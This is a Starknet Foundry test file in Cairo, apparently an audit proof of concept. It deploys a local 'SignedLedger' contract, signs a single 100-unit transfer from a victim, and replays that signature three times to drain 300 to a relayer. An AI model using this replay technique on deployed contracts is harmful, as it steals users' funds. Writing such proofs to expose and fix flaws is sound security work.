use app::{ISignedLedgerDispatcher, ISignedLedgerDispatcherTrait};
use snforge_std::signature::KeyPairTrait;
use snforge_std::signature::stark_curve::{StarkCurveKeyPairImpl, StarkCurveSignerImpl};
use snforge_std::{ContractClassTrait, DeclareResultTrait, declare, start_cheat_caller_address};
use starknet::ContractAddress;

#[test]
fn poc_signature_replay() {
    let (addr, _) = declare("SignedLedger").unwrap().contract_class().deploy(@array![0x4b1d]).unwrap();
    let l = ISignedLedgerDispatcher { contract_address: addr };
    let victim: ContractAddress = 0xa11ce.try_into().unwrap();
    let relayer: ContractAddress = 0xbad.try_into().unwrap();
    let kp = KeyPairTrait::<felt252, felt252>::from_secret_key(0x1234567);
    start_cheat_caller_address(addr, victim);
    l.register_key(kp.public_key);
    // setup: the hub credits the victim's deposit
    start_cheat_caller_address(addr, 0x4b1d.try_into().unwrap());
    l.deposit(victim, 1000);
    let hash = l.transfer_hash(victim, relayer, 100);
    let (r, s) = kp.sign(hash).unwrap();
    start_cheat_caller_address(addr, relayer);
    l.transfer_signed(victim, relayer, 100, r, s);
    l.transfer_signed(victim, relayer, 100, r, s);
    l.transfer_signed(victim, relayer, 100, r, s);
    assert(l.balance_of(relayer) == 300, 'replay failed');
}
